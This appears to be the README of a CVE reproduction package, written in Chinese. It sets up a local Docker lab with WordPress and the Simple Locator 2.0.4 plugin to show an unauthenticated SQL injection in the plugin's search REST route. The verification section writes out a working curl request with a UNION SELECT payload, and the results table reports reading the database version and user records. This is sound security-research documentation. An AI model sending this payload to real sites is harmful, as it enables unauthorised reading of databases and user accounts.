# Simple Locator 2.0.4（WordPress 插件）—— 复现镜像 + CVE-2026-162639 复现交付

本目录是交付根目录：一个 WordPress 7.2 + Simple Locator **2.0.4** 的单容器复现镜像（`role=repro`），
以及 CVE-2026-162639（未认证 SQL 注入：公开 REST 路由 `GET /?rest_route=/simplelocator/v2/search/`
的 `taxfilter` 数组参数未过滤/未参数化，被 `LocationSearch::taxonomyJoins()` 拼进
`term_taxonomy_id IN (...)`，可被未认证请求用 UNION 读数据库）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-162639.md`
- PoC：`poc/cve-2026-162639.py`；证据：`evidence/CVE-2026-162639.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-162639-nvd-candidates.md`（关键词 `simple-locator`，命中 6 / 候选 5 / 已选 0，未扩张）
- 注意：任务/triage 文字把该产品写成「Craft CMS 插件」，实际是 **WordPress 插件** Simple Locator
  （`kylephillips/simple-locator`，代码路径 `app/Services/LocationSearch/LocationSearch.php` 一致）；详见报告 §2。

## 镜像

- 交付镜像 tag：`simple-locator:2.0.4`；digest：
  `sha256:e95c089148cd4be6609b512fa49e019fe9e5156a8c93d4a5ea2548056d3b1770`
- 体积：356,624,856 字节（约 340 MiB）；瘦身审计 `profile=repro-rebuild`：
  `before_bytes=897017678` → `after_bytes=356624856`，methods：
  `multi-stage-build, no-install-recommends, same-layer-apt-clean, drop-docs-man-locale-perl,
  mariadb-server-core, shrink-innodb-redo-log-96m-to-8m, drop-unused-themes-and-akismet`
- 交付 tar：放在**交付目录之外**的外部 tar 目录（不随本目录下发）；校验和以 `MANIFEST.json` 的
  `tar_sha256=533e7850dc5381e24096e53474338d0f0a28b5c3addfb44002e3a16908ac9c7e`、
  `tar_bytes=364416512` 为准（在外部 tar 目录按 sha256 匹配，无 `.tar.sha256` 伴生文件）。
- 镜像内容（单容器全栈）：
  - `debian:bookworm-slim` + PHP 8.2.37 CLI（内置 HTTP server `:8080` + `router.php`）
  - MariaDB 10.11.19（`mariadb-server-core` / `mariadb-client-core`，容器内 `127.0.0.1:3306`）
  - WordPress 7.2（wordpress.org `wordpress-7.2.tar.gz`）
  - Simple Locator 2.0.4（wordpress.org `simple-locator.2.0.4.zip`，含 `vendor/`）
- 构建材料（Dockerfile / Dockerfile.before / entrypoint.sh / install-wp.php / wp-config.php /
  router.php / mysql-lab.cnf / 两个原始包）在交付目录之外的 `w025-work/build/`，可据此重建。
- 镜像交付 tag 不含私有命名空间前缀（私有前缀不写进交付件）。

## 导入镜像

```bash
docker load -i <交付的外部 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':2\.0\.4$' | head -1)
echo "$IMG"     # simple-locator:2.0.4
# 校验 tar sha256 与 MANIFEST.json 的 image.tar_sha256 对比（sha256sum <tar 文件>）
```

## 启动

```bash
# 仅绑定 127.0.0.1（推荐）；也可用 -P，但每次端口都不同，必须用 docker port 现查
docker run -d --name sl-repro -p 127.0.0.1:18075:8080 simple-locator:2.0.4

# 等就绪（内置 MariaDB 数据目录已烘焙在镜像里，启动约 5–15 秒）
for i in $(seq 1 40); do
  curl -s --noproxy '*' -o /dev/null -w '%{http_code}' 'http://127.0.0.1:18075/' | grep -q 200 && break; sleep 2
done
docker logs sl-repro 2>&1 | tail -3
docker port sl-repro        # 127.0.0.1:18075 -> 8080/tcp（若用 -P 则是随机宿主端口）
```

- 站点与默认凭据（实验用弱口令，见安全声明）：
  - 站点标题 `Simple Locator Lab`；管理员 `admin` / `Admin-Passw0rd!2026`（id=1，administrator）
  - 数据库 `wordpress`，用户 `wp` / `wppass`（容器内 `127.0.0.1`），表前缀 `wp_`
  - 固定链接：朴素（plain）—— REST 用 `/?rest_route=...`，`/wp-json/...` 需要固定链接重写（本镜像未配置）
  - 预置数据：已发布 `location` 两条：`Simple Locator Lab Alpha`（id 10，分类 Uncategorized，
    term_taxonomy_id=1）、`Simple Locator Lab Beta`（id 11，无分类）；`wpsl_*` postmeta 完整
  - 数据库在容器内 `/var/lib/mysql`：**不挂卷删容器即丢数据**；容器内数据目录不可写回宿主外
- 环境：`WP_HTTP_BLOCK_EXTERNAL=true`、`DISABLE_WP_CRON=true`（lab 无外网），
  `WP_HOME`/`WP_SITEURL` 由请求 `Host` 头动态推导（任意映射端口可用）。

## 一键验证

```bash
# 对照 A：无 taxfilter → 2 条预置 location
curl -s --noproxy '*' 'http://127.0.0.1:18075/?rest_route=/simplelocator/v2/search/&allow_empty_address=true'
# 对照 B：合法 term_taxonomy_id=1 → 1 条 Alpha
curl -s --noproxy '*' 'http://127.0.0.1:18075/?rest_route=/simplelocator/v2/search/&allow_empty_address=true&taxfilter%5Bcategory%5D%5B0%5D=1'
# 对照 C：不存在的纯数字 id → 0 条
curl -s --noproxy '*' 'http://127.0.0.1:18075/?rest_route=/simplelocator/v2/search/&allow_empty_address=true&taxfilter%5Bcategory%5D%5B0%5D=999999'
# 触发：未认证 UNION 注入（10 列）→ results[0].title == "SL_SQLI_PROBE"
curl -s --noproxy '*' -G 'http://127.0.0.1:18075/' \
  --data-urlencode 'rest_route=/simplelocator/v2/search/' \
  --data-urlencode 'allow_empty_address=true' \
  --data-urlencode "taxfilter[category][0]=0) UNION SELECT 'SL_SQLI_PROBE',2,3,4,5,6,7,8,9,10 FROM (SELECT 'location' AS post_type,'publish' AS post_status) AS t -- "
```

（列数取决于站点设置的结果字段数：本镜像默认 6 个结果字段 + title/id + latitude/longitude = 10 列。）

## 已知现象 / 踩坑

- **抓包端口**：用 `-p 127.0.0.1:18075:8080` 发布时，宿主机流量经 docker DNAT 后以**容器端口 8080**
  出现在 `any` 接口；`--iface lo --capture-port 18075` 会抓到 **0 帧**。抓包请用
  `--capture-filter "tcp port 8080" --iface any`。
- REST 端点走 `/?rest_route=/simplelocator/v2/search/`（plain permalinks）；访问
  `/wp-json/simplelocator/v2/search/` 会返回首页 HTML（200），不是 JSON。
- PHP 内置服务器单进程顺序处理请求，无需并发；请求很轻。
- 为瘦身删掉了未启用的自带主题（twentytwentythree/four/five）与 `akismet`、`hello.php`；后台 UI 未做功能测试
  （REST 端点不受影响）。
- 若首次 `docker run` 后立刻请求得到 500，等几秒重试（MariaDB 启动轮询在 entrypoint 里已完成，
  通常不会出现）。

## 安全声明

- 默认口令很弱（`admin` / `Admin-Passw0rd!2026`、DB `wp` / `wppass`），这是**漏洞复现实验环境**，
  严禁暴露到公网或不可信网络；只绑定 `127.0.0.1` 或隔离内网，用完 `docker rm -f sl-repro`。
- 镜像内含已知漏洞的插件（Simple Locator 2.0.4），仅用于授权测试/研究。

## 这个环境不展示什么（边界）

- 动态只验证了 **2.0.4**；2.0.2 / 2.0.3 只做源码静态比对（`LocationSearch.php` 三版逐字节相同，
  sha256 `deb1c9e490110122ace2f01f309a718082f1b5e58ef654eb722e43c63b9d7d98`）。
- 只演示了未授权**读**（UNION 读库名/版本/`wp_users`）；未演示写入/篡改（该 sink 是单条 SELECT，
  mysqli 不执行堆叠语句；`INTO OUTFILE` 等未测）。triage 文字中的"读写/篡改"在本环境未获写侧实测支持。
- 未测时间/报错盲注、WAF/缓存、多站点、`/wp-json/` 美化路由、后台 UI。
- 公告站点列数 12（其有 8 个结果字段），本镜像 10 列（默认 6 个结果字段）；注入原理与列数自适应要求一致。

## 扩展检索

- 按 `expand.*`（enabled、单跳、same_product_only、av_network_only、max_candidates=5）执行
  `nvd-search.sh --seed CVE-2026-162639`：`NVD_SEARCH: OK found=6 selected=0 channel=api+cveorg keyword=simple-locator`。
- 5 条候选全部被策略跳过（4 条 `other-product`、1 条 `version-mismatch`），`selected=[]`，本轮未扩张、
  未启动任何候选复现；详情见 `docs/CVE-2026-162639-nvd-candidates.md`。
- 降级说明：`nvd-search.sh` 不支持 `--exclude-ids-file`，已人工将候选/命中 ID 与历史 PASS 列表比对（均不冲突）；
  NVD 网页搜索不可用，降级为 NVD API keywordSearch + CVE.org。

## 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162639 | PASS | 256 | evidence/CVE-2026-162639.pcap | poc/cve-2026-162639.py | REPORT-CVE-2026-162639.md | unauth GET /?rest_route=/simplelocator/v2/search/&allow_empty_address=true&taxfilter[category][0]=<0) UNION SELECT ... -- > reflects injected SQL in results[0].title (marker SL_SQLI_RV-f35571f11f96d78b9a8e7ff2); controls: no-taxfilter=2, ttid=1=1 (Alpha), ttid=999999=0; DATABASE()/VERSION()=wordpress\|10.11.19-MariaDB-0+deb12u1; wp_users read=admin:admin@example.invalid; quoted payload=SL_SQLI_Q_RV-f35571f11f96d78b9a8e7ff2 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
